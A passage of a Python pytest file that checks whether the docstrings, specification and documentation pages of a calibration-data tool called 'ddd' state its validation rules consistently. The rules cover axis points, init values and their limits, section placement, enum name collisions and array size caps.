        assert "The rule the points of an axis are held to, weighed raw" in rule
        assert (
            "``ddd gui``'s values grid keeps the points of an axis rising by it, refusing in the "
            "check's own sentence a change that would leave them not rising where they rose "
            "before it"
        ) in rule
        sentence = self.said(points_not_rising.__doc__)
        assert "the sentence the check files of the points once they are written" in sentence
        kept = self.said(object_values_module._rising_kept.__doc__)
        assert "a cell its init does not state being the zero the startup code makes of it" in (
            kept
        )
        assert "refused, they are the finding it would file of them" in kept
        assert "is mended a cell at a time, whatever each cell leaves" in kept
        axis = self.said(_Analysis._check_axis_points.__doc__)
        assert (
            "Which point first fails to rise is :func:`~ddd.models.common.first_fall`'s, the rule "
            "``ddd gui``'s values grid keeps the points of an axis rising by"
        ) in axis

    def test_each_plan_of_the_grid_says_it_keeps_an_axis_rising(self) -> None:
        """1:M4 in ``ddd gui``, sentence by sentence: the module and each of the values grid's
        three plans say they refuse a change that would leave an axis's points not rising, and
        the rule's helpers say what they weigh."""
        plans = self.said(object_values_module.__doc__)
        assert "a change leaving the points of an axis that rise not rising" in plans
        one = self.said(object_values_module.set_cell.__doc__)
        assert (
            "Refused where the object is an axis whose points rise and the cell would leave them "
            "not rising (:func:`_rising_kept`)"
        ) in one
        several = self.said(object_values_module.set_cells.__doc__)
        assert (
            "then the points of an axis that rise, left not rising by the cells together "
            "(:func:`_rising_kept`); then a producing declaration"
        ) in several
        table = self.said(object_values_module.set_values.__doc__)
        assert (
            "A table that would leave the points of an axis that rise not rising is refused "
            "before that (:func:`_rising_kept`)."
        ) in table
        after = self.said(object_values_module._points_after.__doc__)
        assert (
            "An axis's points as its ``init`` states them once ``cells`` - each a column and the "
            "raw count given for it - are set the way :func:`set_cell` and :func:`set_cells` set "
            "them: each where it stands while the init holds every one of them, and otherwise the "
            "whole init written out to the shape with the zeros the startup code makes "
            "(:func:`_filled_out`)."
        ) in after
        kept = self.said(object_values_module._rising_kept.__doc__)
        assert (
            "Refuse a change that would leave the points of an axis not rising where they rose "
            "before it, in the sentence ``init-invalid`` files of such points."
        ) in kept
        assert "They rose before it where every point the axis has" in kept
        assert (
            "is one its storage holds (:func:`~ddd.models.common.init_problem`) and stands above "
            "the one before it (:func:`~ddd.models.common.first_fall`)."
        ) in kept
        assert (
            "``after`` is the points the init states once the change is made, which the check "
            "weighs"
        ) in kept
        assert (
            "An axis whose points did not rise - written falling or standing still, filled by a "
            "scalar, short of points whose zeros do not rise, or holding a point its storage does "
            "not hold -"
        ) in kept

    def test_the_rule_and_the_check_s_sentence_say_which_point_they_name(self) -> None:
        """1:M4, sentence by sentence: the rule says which point it answers, the check's sentence
        what it says and whose that point is, and the check where its sentence comes from."""
        rule = self.said(common_module.first_fall.__doc__)
        assert (
            "The index of the first of ``points`` that is not above the one before it - below it "
            "or equal to it - or ``None`` where each is above the one before it: where points "
            "first fail to rise strictly."
        ) in rule
        assert "``ddd check`` reports the points of an axis by it (``init-invalid``)" in rule
        sentence = self.said(points_not_rising.__doc__)
        assert (
            "What ``init-invalid`` says of the points of axis ``name`` where they do not rise "
            "strictly, naming the first that is not above the one before it, and that one; "
            "``None`` where each is."
        ) in sentence
        assert "Which point that is is :func:`~ddd.models.common.first_fall`'s." in sentence
        assert (
            "``ddd gui``'s values grid refuses in this sentence a change that would leave the "
            "points of an axis not rising where they rose before it"
        ) in sentence
        words = self.said(_not_rising.__doc__)
        assert (
            "The sentence ``init-invalid`` files of the points of axis ``name`` that do not rise, "
            "``said`` saying where."
        ) in words
        axis = self.said(_Analysis._check_axis_points.__doc__)
        assert (
            "and the sentence :func:`points_not_rising`'s, which the grid refuses a change in."
        ) in axis


class TestEveryHomeOfTheOneStorageRuleSaysIt:
    """2:M5, pinned by claim in each home: one rule answers which way a value is wrong for its
    storage, ``ddd check`` and the values grid of ``ddd gui`` ask it, and each says what it finds
    in words of its own."""

    @staticmethod
    def said(text: str | None) -> str:
        return flattened(text or "")

    def test_the_rule_says_it_is_the_one_reading_and_whose_the_words_are(self) -> None:
        rule = self.said(common_module.init_problem.__doc__)
        assert "The one reading of what a storage holds." in rule
        assert (
            "``init-invalid`` refuses the ones it finds wrong, and ``init-outside-limits`` weighs "
            "only the others"
        ) in rule
        assert (
            "``ddd gui``'s values grid refuses a value it is asked to write by it, so that a value "
            "the grid writes is one the check reads back. What each of them says of a way is its "
            "own."
        ) in rule
        assert (
            "The loader's bound of 64 bits on a whole number (:func:`within_64_bits`) is not one "
            "of the ways"
        ) in rule
        ways = self.said(common_module.InitProblem.__doc__)
        assert "a value is wrong in the first of them that holds of it, and in that one alone" in (
            ways
        )
        source = flattened(Path(common_module.__file__ or "").read_text(encoding="utf-8"))
        assert "which a truth value is not, whatever count it stands for" in source
        assert "it is wrong about the datatype, not about what the datatype can reach" in source

    def test_the_check_and_the_grid_each_say_they_ask_it(self) -> None:
        sorting = self.said(_init_by_fault.__doc__)
        assert (
            "the rule ``ddd gui``'s values grid refuses a value by too; what is said of each way, "
            "and how its values are spelled, is the check's own"
        ) in sorting
        grid = self.said(object_values_module._acceptable.__doc__)
        assert (
            "the rule a value is written by is the rule it is read back by, and only the words "
            "are this module's"
        ) in grid

    def test_each_way_a_value_is_wrong_says_what_it_is(self) -> None:
        """2:M5, sentence by sentence: the rule says what it answers and what every other
        datatype holds, and each way what it is."""
        ways = self.said(common_module.InitProblem.__doc__)
        assert (
            "A way a value can be wrong for the storage it is written into (:func:`init_problem`)."
        ) in ways
        source = flattened(Path(common_module.__file__ or "").read_text(encoding="utf-8"))
        assert '"""``true`` or ``false`` written for a number.' in source
        assert (
            "A number written with a fraction where the storage holds whole counts: ``2.5`` on a "
            "``uint8``, and ``1.0`` too, which is spelled as a fraction, and either on a "
            "``boolean``, whose counts are 0 and 1."
        ) in source
        assert (
            "Below the storage's :attr:`~Datatype.raw_min` or above its :attr:`~Datatype.raw_max`."
        ) in source
        assert (
            "Inside a float's range and too small for it, so that what it stores is zero "
            "(:meth:`Datatype.rounds_to_zero`), which is not the value written."
        ) in source
        rule = self.said(common_module.init_problem.__doc__)
        assert (
            "Which way ``value`` is wrong for the storage ``datatype`` gives it, or ``None`` where "
            "that storage holds it as it is written."
        ) in rule
        assert (
            "Every other datatype holds a number of its range, a whole one where it is an "
            "integer, and one a float stores as itself, not as zero."
        ) in rule
        assert (
            "it holds of every number a description states, before any storage is known, and a "
            "float holds a whole number past it as the float nearest it, which is how the grid "
            "writes one."
        ) in rule

    def test_the_check_and_the_grid_say_whose_the_way_is_and_how_the_grid_words_it(self) -> None:
        """2:M5, sentence by sentence: the check and the grid each say whose the way is, and the
        grid how it words each way and what it asks after the rule."""
        sorting = self.said(_init_by_fault.__doc__)
        assert "The way is :func:`~ddd.models.common.init_problem`'s, the rule" in sorting
        grid = self.said(object_values_module._acceptable.__doc__)
        assert (
            "Which way a value is wrong for its storage is "
            ":func:`~ddd.models.common.init_problem`'s, the rule ``ddd.analysis``'s own init "
            "check sorts an ``init`` by"
        ) in grid
        assert (
            "Asked after the rule, so that a number the datatype cannot hold at all is still "
            "refused as not fitting."
        ) in grid
        words = self.said(object_values_module._refused_for.__doc__)
        assert (
            "What :func:`_acceptable` says of ``raw`` wrong for its storage in ``way``: every way "
            "is one sentence for a ``boolean``, which holds a truth value and nothing else, as "
            "the check says it."
        ) in words


class TestEveryHomeOfInitOutsideLimitsSaysIt:
    """The limits half of 1:M4, pinned by claim in each home: ``init-outside-limits`` weighs an
    init the storage holds, on its reading, against the limits its object resolves to."""

    @staticmethod
    def said(text: str | None) -> str:
        return flattened(text or "")

    def test_spec_3_weighs_an_init_against_the_limits(self) -> None:
        bullet = self.said(SPEC.split("- `init` is a scalar or a nested list")[1].split("\n- `")[0])
        assert "It is weighed against the limits through its conversion" in bullet
        assert "is `init-outside-limits`, a warning" in bullet
        assert "by another declaration of the object or by the scalar type it names" in bullet
        assert "the value can be stored and the limits are the range a calibration tool" in bullet
        assert "The reading is weighed exactly where it is a whole number" in bullet
        assert "taken of the magnitudes that produced it - the count times the factor" in bullet
        assert "so a reading at a limit is no finding for rounding, a limit of 0 among" in bullet
        assert "3 counts of 0.7 less 2.1 compute -4.4e-16, and are on it" in bullet
        assert "limits nobody states are derived from the storage and hold every value" in bullet
        assert "but an enum conversion's, which are the span of its enumerators and are" in bullet
        assert "an object stating no `init` states nothing to weigh" in bullet
        assert "Within that span it is not compared against the enumerators themselves" in bullet
        assert "a value no enumerator names is no finding" in bullet
        assert "compared neither against the limits" not in bullet

    def test_spec_4_says_what_the_warning_weighs(self) -> None:
        entry = self.said(SPEC.split("- `init-outside-limits`:")[1].split("\n- `")[0])
        assert "reads, through its conversion, outside the limits the object resolves to" in entry
        assert "those another declaration of the object states, or those of the scalar" in entry
        assert "so it is no `init-invalid`" in entry
        assert "a `--strict` build stops at it" in entry
        assert "`-W init-outside-limits=ignore` relaxes it" in entry
        assert "exactly where it is a whole number" in entry
        assert "taken of the magnitudes that produced it and of the limit, not of the" in entry
        assert "`32767` counts of `0.1` against a `max` of `3276.7`, or 3 counts of" in entry
        assert "less `2.1`, which compute `-4.4e-16`, against a `min` of 0" in entry
        assert "A value the storage does not hold is `init-invalid` alone" in entry
        assert "limits nobody states hold every value the storage does, but an enum" in entry
        assert "and where nobody states any, the span of the enumerators of its enum" in entry
        assert "a note names the enum whose span an init is weighed against" in entry

    def test_the_reference_row_says_what_the_warning_weighs(self) -> None:
        row = CONSISTENCY_CHECKS.split("* - ``init-outside-limits``")[1].split("\n   * - ")[0]
        said = self.said(row)
        assert "reads, through its conversion, outside the limits the object resolves to" in said
        assert "named in a note, another declaration's or those of the scalar type" in said
        assert "and where nobody states any, the span of the enumerators of an enum" in said
        assert "a note naming the enum - a value no enumerator names within it is no" in said
        assert "so the object starts where the tool would not set it" in said
        assert "exactly where it is a whole number" in said
        assert "taken of the magnitudes that produced it - the count times the factor" in said
        assert "a limit of 0 that a count and an offset cancel to among them" in said
        assert "``init-invalid`` alone" in said
        assert "``-W init-outside-limits=ignore`` relaxes it" in said

    def test_the_registry_says_what_the_warning_weighs(self) -> None:
        weighs = (
            "reads, through its conversion, outside the limits stated for its object, or, where "
            "none are, outside the span of its enumeration"
        )
        assert weighs in CHECKS["init-outside-limits"].description

    def test_the_variable_page_says_the_two_are_weighed(self) -> None:
        page = self.said(PAGES["docs/file_formats/variable_definition.rst"])
        assert "DDD weighs the one against the other through the conversion" in page
        assert "``-500`` here, is ``init-outside-limits``, a warning" in page
        assert "since the storage holds it and a calibration tool would not offer it" in page

    def test_the_docstrings_say_what_the_warning_weighs(self) -> None:
        check = self.said(_Analysis._check_init_within_limits.__doc__)
        assert "The storage holds the value, so it is no ``init-invalid``" in check
        assert "the declaration, another declaration of the object, or the scalar type" in check
        assert "an integer's count under a conversion that computes nothing, is compared" in check
        assert "the relative tolerance taken of the magnitudes that produced it and of the" in check
        assert "a limit of 0 that the count and the offset cancel to among them" in check
        assert "a derived range holds every value the storage does but an enumeration's" in check
        assert "an init is weighed against that span as against stated limits" in check
        assert "so a value between two of them is no finding" in check
        assert "a declaration only has :attr:`DeclarationRef.resolved` by naming one" in (
            self.said(_named_type.__doc__)
        )
        assert "Only the values the storage holds are weighed" in check
        assert "``init-invalid``, unless ``check`` names another" in self.said(
            _Analysis._report_init.__doc__
        )
        sorting = self.said(_init_by_fault.__doc__)
        assert "for the check that refuses the rest and for ``init-outside-limits``" in sorting
        assert "a value is wrong in the first way that holds of it" in sorting
        reading = self.said(reads_outside.__doc__)
        assert "taken of the magnitudes that produce the reading" in reading
        assert "the count times the factor, the offset - and of the limit" in reading
        assert "``-4.440892098500626e-16``, the tail of terms near 2.1" in reading
        assert "which nothing computed - is compared exactly" in reading
        assert "weighed on its own magnitude and the limit's" in reading
        assert "A reading that is not finite is outside, every limit being finite" in reading
        assert "a count whose product with the factor runs past the largest float" in reading
        assert (
            "No infinity is close to a finite number, however wide the tolerance taken of the "
            "product, which is infinite as well (:func:`math.isclose`)."
        ) in reading
        tolerance = self.said(is_below.__doc__)
        assert "in the two places that weigh one" in tolerance
        assert ":func:`reads_outside` takes the same tolerance of the magnitudes" in tolerance

    @pytest.mark.parametrize(
        "claim",
        [
            "It is said with the words that lead to it from the raw value: a number or a name "
            "after an ``=``, ``= 40 degC`` or ``= STATE_OK``.",
            "A count whose product with the factor runs past the largest float, which a "
            "``float64`` under a factor above 1 holds where limits are stated beside the pair, "
            "reads as no number, and is said in words: ``which reads past the largest float``, "
            "or ``which reads below the lowest float`` on the other side, where python's ``inf`` "
            "was.",
            "The ``init-outside-limits`` finding, ``ddd list``'s init column and the editor's "
            "hover each put it after the raw value as it comes.",
        ],
        ids=["the-words-before-a-reading", "a-reading-past-the-largest-float", "its-three-readers"],
    )
    def test_a_reading_past_the_largest_float_is_said_in_words(self, claim: str) -> None:
        """1:M4: what ``raw_reading`` says of a reading, a number, a name, or one that is none."""
        assert claim in self.said(conversion_module.raw_reading.__doc__)

    def test_the_grid_says_the_analysis_only_warns(self) -> None:
        grid = self.said(object_values_module._acceptable.__doc__)
        assert (
            "the analysis weighs an init against them only to warn (``init-outside-limits``)"
            in (grid)
        )
        source = flattened(Path(object_values_module.__file__ or "").read_text(encoding="utf-8"))
        assert "Shown, never enforced: the analysis weighs an init against them only to warn" in (
            source
        )


class TestEveryHomeOfTheSharedSectionRuleSaysIt:
    """1:M8, pinned by claim in each home: ``section-access`` files calibration data placed in a
    ``read-write`` section beside a measurement, which the example templates' ``const`` makes a
    section type conflict."""

    @staticmethod
    def said(text: str | None) -> str:
        return flattened(text or "")

    def test_spec_3_says_why_the_two_share_no_section(self) -> None:
        placement = self.said(SPEC.split("Two checks tie placement")[1].split("\n\n")[0])
        assert "A `read-write` section takes calibration data, `const` data in RAM being" in (
            placement
        )
        assert "a mirrored calibration, but not beside a measurement" in placement
        assert "the example templates define calibration data `const` and a measurement" in (
            placement
        )
        assert "gcc and clang refuse a `const` and a writable object in one section, a" in (
            placement
        )
        assert "a calibration object placed in a `read-write` section that also holds a" in (
            placement
        )
        assert "is `section-access` too, at its `section`, naming that measurement" in placement
        assert "a project whose templates spell the qualifier otherwise relaxes the check" in (
            placement
        )

    def test_spec_4_says_what_the_check_files(self) -> None:
        entry = self.said(SPEC.split("- `section-access`:")[1].split("\n- `")[0])
        assert "or a calibration object in a `read-write` section that also holds a" in entry
        assert "which the example templates make a section type conflict for gcc and" in entry
        assert "they define the one `const` and the other not" in entry

    def test_the_reference_row_says_what_the_check_files(self) -> None:
        row = self.said(CONSISTENCY_CHECKS.split("* - ``section-access``")[1].split("\n   * - ")[0])
        assert "``const`` data in RAM is a mirrored calibration. But not beside a measurement" in (
            row
        )
        assert "the example templates define calibration data ``const`` and a measurement" in row
        assert "gcc and clang refuse a ``const`` and a writable object in one section" in row
        assert "so a calibration object in a ``read-write`` section that also holds a" in row
        assert "is reported at its ``section``, with a note at the measurement's" in row
        assert "A project whose templates spell the qualifier otherwise relaxes it." in row

    def test_every_home_says_a_reader_s_claim_places_nothing(self) -> None:
        placement = self.said(SPEC.split("Two checks tie placement")[1].split("\n\n")[0])
        assert "A reader's `section`, which `consumer-storage` refuses, places nothing, so it" in (
            placement
        )
        assert "is not weighed in the pair" in placement
        row = self.said(CONSISTENCY_CHECKS.split("* - ``section-access``")[1].split("\n   * - ")[0])
        assert "A reader's ``section``, refused as ``consumer-storage``, places nothing and is" in (
            row
        )
        assert "not weighed in the pair." in row
        check = self.said(_Analysis._check_sections.__doc__)
        assert "A reader's ``section`` places nothing - ``consumer-storage`` refuses the claim" in (
            check
        )
        assert "and the object lies where its producer puts it - so it is not weighed in the" in (
            check
        )

    def test_the_registry_says_it(self) -> None:
        shares = (
            "or shares a read-write one with calibration data, which the example templates "
            "define const"
        )
        assert shares in CHECKS["section-access"].description

    def test_the_sections_page_says_it(self) -> None:
        page = self.said(PAGES["docs/file_formats/sections.rst"])
        assert "But not in a read-write section that holds a measurement as well" in page
        assert "gcc and clang refuse the two in one section as a section type conflict" in page
        assert "So that is ``section-access`` too, at the calibration object's ``section``" in (
            page
        )
        assert "with a note at the measurement's; a project whose templates spell the" in page

    def test_the_sections_page_shows_what_the_check_prints(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
    ) -> None:
        """The page's project, its ``Gain`` placed in ``.fast_ram`` beside ``Speed``."""
        from conftest import write_tree

        files = json.loads(json.dumps(SECTIONS_PROJECT))
        files["a.ddd.json"]["component"]["interface"][1]["definition"]["section"] = ".fast_ram"
        write_tree(tmp_path, files)
        monkeypatch.chdir(tmp_path)
        main(["check", "p.ddd.json"])
        printed = capsys.readouterr()
        lines = (printed.out + printed.err).splitlines()
        page = PAGES["docs/file_formats/sections.rst"]
        shown = page.split("# the same project with 'Gain' in '.fast_ram', beside 'Speed'\n")[1]
        finding, note = (line.strip() for line in shown.splitlines()[:2])
        assert finding in lines
        assert note in [line.strip() for line in lines]

    def test_the_faq_says_it(self) -> None:
        faq = self.said(PAGES["docs/faq.rst"])
        assert "and so is calibration data placed in a ``read-write`` section beside a" in faq
        assert "which the example templates define ``const`` and the measurement not, a" in faq
        assert "section type conflict for gcc and clang" in faq

    def test_the_docstring_says_it(self) -> None:
        check = self.said(_Analysis._check_sections.__doc__)
        assert "A ``read-write`` section takes calibration data - ``const`` data in RAM is a" in (
            check
        )
        assert "and measurements, but not the two together" in check
        assert "the example templates define calibration data ``const`` and a measurement" in (
            check
        )
        assert "gcc and clang refuse a ``const`` and a writable object in one section" in check
        assert "So each calibration object placed beside a measurement is ``section-access``" in (
            check
        )
        assert "naming the measurement there that is first by name, so that the order the" in (
            check
        )
        assert "with a note at its placement" in check
        assert "A project whose templates spell the qualifier otherwise relaxes the check." in (
            check
        )


class TestEveryHomeOfTheEnumNameRuleSaysIt:
    """5:M8, pinned by claim in each home: an enum and an enumerator of one name, of that enum or
    of another, are ``name-collision``, the typedef name and the enumerator sharing the types
    header's namespace."""

    @staticmethod
    def said(text: str | None) -> str:
        return flattened(text or "")

    def test_spec_4_lists_the_pair_among_those_compared(self) -> None:
        entry = self.said(SPEC.split("- `name-collision`:")[1].split("\n- `")[0])
        assert "an enum and an enumerator of one name, of that enum or of another, whose" in entry
        assert "typedef name and enumerator share the namespace of the types header" in entry

    def test_the_reference_row_lists_the_pair(self) -> None:
        row = self.said(CONSISTENCY_CHECKS.split("* - ``name-collision``")[1].split("\n   * - ")[0])
        assert "an enum and an enumerator of one name, of that enum or of another" in row
        assert "(the enum's typedef name and the enumerator share that namespace in the types" in (
            row
        )

    def test_the_faq_says_an_enum_is_not_named_like_an_enumerator(self) -> None:
        faq = self.said(PAGES["docs/faq.rst"])
        assert "no variable may be named like an enumerator, and no enum either, of its own" in faq
        assert "since the ``typedef enum`` makes the enum's name an identifier beside them" in faq
        assert "each is reported as ``name-collision``" in faq

    def test_the_docstring_says_it(self) -> None:
        check = self.said(_Analysis._check_enumerator_collisions.__doc__)
        assert "and an enum cannot share one with an enumerator" in check
        assert "The types header makes an enum's name a typedef name beside the enumerators" in (
            check
        )
        assert "so an enumerator spelling it, of that enum or of another, is the same clash" in (
            check
        )
        assert "which gcc refuses as a symbol redeclared as another kind" in check
        assert "Filed at the enum that states the enumerator, with a note at the enum it names" in (
            check
        )
        assert "an enum stated twice is one typedef, and one finding" in check


class TestEveryHomeOfTheScalarInputRuleSaysIt:
    """7:M13, pinned by claim in each home: the ``input`` of an axis is a scalar measurement, so
    an array and a string are ``reference-kind`` as a structured object is."""

    @staticmethod
    def said(text: str | None) -> str:
        return flattened(text or "")

    def test_spec_3_holds_the_input_to_a_scalar(self) -> None:
        bullet = self.said(SPEC.split("- `input` names the measurement that indexes an axis")[1])
        bullet = bullet.split(" - `")[0]
        assert "It **must** be a scalar one as well: an array is refused the same way" in bullet
        assert "because the input quantity names a measurement whole and never one of its" in (
            bullet
        )
        assert "and so is a `string` object, which holds text rather than a number" in bullet

    def test_spec_4_says_an_array_and_a_string_are_the_wrong_kind(self) -> None:
        entry = self.said(SPEC.split("- `unknown-reference`, `reference-kind`:")[1])
        entry = entry.split(" - `")[0]
        assert "So are an array and a `string` object, though each has a record" in entry
        assert "the input quantity names a measurement whole, never one of its elements" in entry
        assert "and a string holds text, where an axis is indexed by one number" in entry

    def test_the_reference_row_says_it(self) -> None:
        row = self.said(CONSISTENCY_CHECKS.split("* - ``reference-kind``")[1].split("\n   * - ")[0])
        assert "So are an array and a string, which have a record each" in row
        assert "the a2l's input quantity names a measurement whole, never one of its" in row
        assert "and a string holds text, where an axis is indexed by one number" in row

    def test_the_variable_page_says_it(self) -> None:
        page = self.said(PAGES["docs/file_formats/variable_definition.rst"])
        assert "It has to be a scalar too: an array is refused the same way" in page
        assert "since the a2l's input quantity names a measurement whole and never one of its" in (
            page
        )
        assert "and so is a string, which holds text rather than a number" in page

    def test_the_input_list_names_what_it_lists_beyond_a_scalar(self) -> None:
        listed = self.said(variable_keys_module._objects.__doc__)
        assert (
            "A measurement that is an instance of a declared structure, an array or a string"
            in (listed)
        )
        assert "is listed with the rest, although an ``input`` may name none of them" in listed

    def test_the_model_and_the_check_say_it(self) -> None:
        field = self.said(Axis.model_fields["input"].description)
        assert "And a scalar one: an array is refused the same way" in field
        assert "the input quantity naming a measurement whole and never one of its elements" in (
            field
        )
        assert "and so is a string, which holds text rather than a number" in field
        check = self.said(_Analysis._refuse_reference.__doc__)
        assert "The measurement an axis names as its ``input`` is held to one value besides" in (
            check
        )
        assert "a structured object, an array and a string are each the wrong kind for it" in (
            check
        )
        assert "the input quantity of the a2l names an array whole and never one of its" in check
        assert "and a string holds text" in check
        assert "Refused before the units of the two are compared, so a refused input is one" in (
            check
        )


class TestEveryHomeOfTheMemberCapsSaysThem:
    """Decision 18.1 (5:M16, 18:M1), pinned by claim in each home: a member's shape is held to a
    declaration's caps over the member alone, and a structure of no leaf is not spread out; the
    element cap's reason is the one that holds of an array of values."""

    @staticmethod
    def said(text: str | None) -> str:
        return flattened(text or "")

    def test_spec_3_3_gives_the_cap_its_reason_and_names_the_member(self) -> None:
        bullet = self.said(SPEC.split("- `dimensions` is a list of sizes")[1].split("\n- `")[0])
        assert "an array of values is one A2L record and one `MATRIX_DIM` however long it is" in (
            bullet
        )
        assert "but the generated C writes one literal per element of an `init` a scalar fills" in (
            bullet
        )
        assert (
            "the dictionary and the A2L carry an entry per member per element of an array of"
            in (bullet)
        )
        assert "because the dictionary, the A2L and the generated code carry every element" not in (
            bullet
        )
        assert "A structure member's shape is held to the same two limits, over the member" in (
            bullet
        )

    def test_spec_3_7_holds_the_member_to_the_caps(self) -> None:
        paragraph = self.said(SPEC.split("A member's shape is held to the limits of a")[1])
        paragraph = paragraph.split("A member naming an external type is opaque bytes")[0]
        assert "at most 64 dimensions and 10 000 000 elements, counted over the member alone" in (
            paragraph
        )
        assert "not over the variables of its structure, which their own shapes and the leaves" in (
            paragraph
        )
        assert "A longer or a larger one is `schema` at the member's `dimensions`, whether or" in (
            paragraph
        )
        assert "the structure is unusable, as is every type nesting it, so a declaration" in (
            paragraph
        )
        assert "A structure that has no leaf, every member below it opaque, is not spread out" in (
            paragraph
        )
        assert "whether a member nests it or a declaration names it: it would add nothing" in (
            paragraph
        )

    def test_spec_3_7_and_the_types_page_give_the_leaf_cap_its_reason(self) -> None:
        """The generated c declares an array of structures once: the dictionary and the a2l are
        what carry an entry for every leaf."""
        paragraph = self.said(
            SPEC.split("An array of structures contributes at most 100 000 leaves")[1]
        ).split(" A leaf is one value member")[0]
        assert paragraph == ", because the dictionary and the A2L carry an entry for every leaf."
        page = self.said(PAGES["docs/file_formats/types.rst"])
        assert "because the dictionary and the a2l carry an entry for every leaf; a wider" in page
        assert "the a2l and the generated code carry every leaf" not in page

    def test_the_faq_counts_the_member_in_its_five_places(self) -> None:
        answer = self.said(PAGES["docs/faq.rst"].split("How large may an array be?")[1])
        assert "the dimensions of one shape, a structure member's as well" in answer
        assert "the elements of an array, a member's counted over the member alone" in answer
        assert "or, past a cap at a structure member, the structure is unusable and every" in (
            answer
        )

    def test_the_types_page_holds_the_member_to_the_caps(self) -> None:
        page = self.said(PAGES["docs/file_formats/types.rst"])
        assert "A member's own shape is held to the caps of a declaration's - at most 64" in page
        assert "counted over the member alone and not over the variables of its structure" in page
        assert "A longer or a larger one is ``schema`` at the member's ``dimensions``, whether" in (
            page
        )
        assert "and the structure is unusable, a declaration naming it dropped as for a chain" in (
            page
        )
        assert "A structure that has no leaf, its members opaque all the way down, adds" in page
        assert (
            "nothing at any of its elements, and is not spread out, whether a member nests it"
            in (page)
        )
        assert "or a declaration names it" in page

    def test_the_variable_page_gives_the_cap_its_reason(self) -> None:
        page = self.said(PAGES["docs/file_formats/variable_definition.rst"])
        assert "an array of values is one a2l record and one ``MATRIX_DIM`` however long it is" in (
            page
        )
        assert "but the generated c writes one literal per element of an ``init`` a scalar" in (
            page
        )
        assert "and an array of structures is spread out into an entry per member per element" in (
            page
        )
        assert (
            "because the dictionary, the a2l and the generated code carry every one of them"
            not in (page)
        )

    def test_the_member_s_docstring_says_it(self) -> None:
        field = self.said(Member.model_fields["dimensions"].description)
        assert "and the shape is held to a declaration's caps: at most 64 dimensions and" in field
        assert "counted over the member alone and not over the variables of its structure" in (
            field
        )
        assert "the 10 000 000 element cap is a declaration's and a map's alone" not in field

    def test_the_caps_docstrings_say_it(self) -> None:
        source = flattened(Path(objects_module.__file__ or "").read_text(encoding="utf-8"))
        assert '"""How many elements one array holds, a structure member\'s as well as a' in source
        assert "although an array of values is one record and one ``MATRIX_DIM`` however long" in (
            source
        )
        assert "A member's shape is held to it over the member alone: a variable of its" in source
        assert "structure is weighed by its own shape, and in the leaves it contributes" in source
        assert "The dictionary, the a2l and the generated code carry every element" not in source
        assert '"""How many dimensions one shape states, a structure member\'s as well as a' in (
            source
        )
        named = self.said(objects_module.dimensions_problem.__doc__)
        assert "``named`` is how the sentence names the array: ``'V'`` for a declaration," in named
        assert "``member 'm' of structure 'T'`` for a structure member, whose shape is held to" in (
            named
        )
        counted = self.said(objects_module.elements_problem.__doc__)
        assert "of a declaration or of a member, ``named`` as :func:`dimensions_problem` names" in (
            counted
        )

    def test_the_analysis_docstrings_say_a_variable_of_no_leaf_is_not_spread_out(self) -> None:
        instance = self.said(_Analysis._build_instance.__doc__)
        assert (
            "A structure that counts no leaf, every member below it opaque, is not spread out"
            in (instance)
        )
        assert "as a member nesting one is not (:meth:`_flatten`)" in instance
        assert "it has no member the a2l describes, and walking its elements, as many as the" in (
            instance
        )
        assert "element cap lets an array hold, was the whole cost" in instance
        fits = self.said(_Analysis._shape_fits.__doc__)
        assert "and by its elements after, the cap every array has, which alone answers for a" in (
            fits
        )
        assert "what still bounds the element paths" not in fits

    def test_the_analysis_docstrings_say_it(self) -> None:
        member = self.said(_Analysis._check_member_dimensions.__doc__)
        assert "Every constant a member's shape names is declared, and the shape is one DDD" in (
            member
        )
        assert "A shape that resolves is held to the caps a declaration's is" in member
        assert "over the member alone and not times the variables of the structure, which" in (
            member
        )
        assert "``schema`` at the member's ``dimensions``, and the structure poisoned as for a" in (
            member
        )
        assert "Weighed here, before the leaves are counted, since the count multiplies the" in (
            member
        )
        assert "a member of three hundred dimensions of the largest count was a number of" in (
            member
        )
        walk = self.said(_Analysis._flatten.__doc__)
        assert (
            "A member nesting a structure that counts no leaf, every member below it opaque,"
            in (walk)
        )
        assert "is passed over: it adds nothing at any of its elements, and walking them was" in (
            walk
        )
        assert "since neither leaf cap weighs a structure of none - two such members a level" in (
            walk
        )
        assert "and arrays of them at three levels were billions of paths" in walk


class TestEveryHomeOfTheMixedShapeRuleSaysIt:
    """Branch 1's entry, pinned by claim in each home: the models refuse a shape whose numbers
    alone pass the cap, each constant it names counted as one, in the sentence the analysis files
    whatever the constant comes to."""

    @staticmethod
    def said(text: str | None) -> str:
        return flattened(text or "")

    def test_the_models_say_it(self) -> None:
        problem = self.said(definition_problem.__doc__)
        assert "and a shape past the caps by its numbers alone, each constant it names" in problem
        assert "the number a constant a shape names comes to, the leaves of a structure" in problem
        refused = self.said(objects_module._refused_by_the_analysis.__doc__)
        assert "the dimensions its shape states and the elements its numbers come to, each" in (
            refused
        )
        assert "constant counted as one, which a constant of any value can only multiply" in (
            refused
        )
        assert "the number a constant comes to, the leaves of a structure" in refused
        written = self.said(objects_module.written_elements_problem.__doc__)
        assert "A constant that dimensions anything is a whole number of at least 1, so it can" in (
            written
        )
        assert "only multiply what the numbers of a shape come to" in written
        assert "a shape whose numbers alone pass the cap is past it whatever the constant is" in (
            written
        )
        assert "and is the definition's to refuse before the project says what the constant" in (
            written
        )
        assert "A shape of numbers alone is said in :func:`elements_problem`'s sentence" in written
        assert "and one naming a constant in a sentence of the least it comes to" in written

    def test_the_analysis_says_it(self) -> None:
        fits = self.said(_Analysis._shape_fits.__doc__)
        assert "the dimensions it states, and the elements its numbers come to, each constant" in (
            fits
        )
        assert "an array of values whose numbers alone pass the cap is said in the models'" in fits
        assert "sentence whatever its constants come to" in fits
        assert "and only one within it by its numbers is weighed as its constants resolve" in fits
        assert "An array of structures is weighed in leaves first, which the models cannot do" in (
            fits
        )
        assert "the structure being another entry: they refuse it too, where its numbers pass" in (
            fits
        )
        assert "the cap, in the sentence of its elements" in fits

    def test_the_pages_say_it(self) -> None:
        developer = flattened(PAGES["docs/developer_documentation.rst"])
        assert "a shape past the caps by its numbers alone, each constant it names counted as" in (
            developer
        )
        assert "a shape of numbers past the caps" not in developer
        editor = flattened(EDITOR_INTEGRATION)
        assert "a shape stays within the caps on its dimensions and on the elements its" in editor
        assert "numbers come to, a constant it names counted as one" in editor
        assert "a shape written in numbers stays within the caps" not in editor


class TestEveryHomeOfTheConditionRulesSaysThem:
